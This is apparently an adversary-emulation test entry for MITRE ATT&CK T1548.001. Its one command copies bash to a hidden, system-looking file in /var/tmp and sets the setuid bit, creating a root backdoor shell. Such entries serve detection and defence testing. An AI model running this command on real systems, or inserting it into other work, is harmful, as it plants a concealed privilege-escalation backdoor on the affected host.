# id: T1548.001-setuid
# attack: T1548.001
# tactic: privilege-escalation
# name: Tạo shell setuid root trong /var/tmp
# executor: victim-root
cp /bin/bash /var/tmp/.sysd && chmod 4755 /var/tmp/.sysd
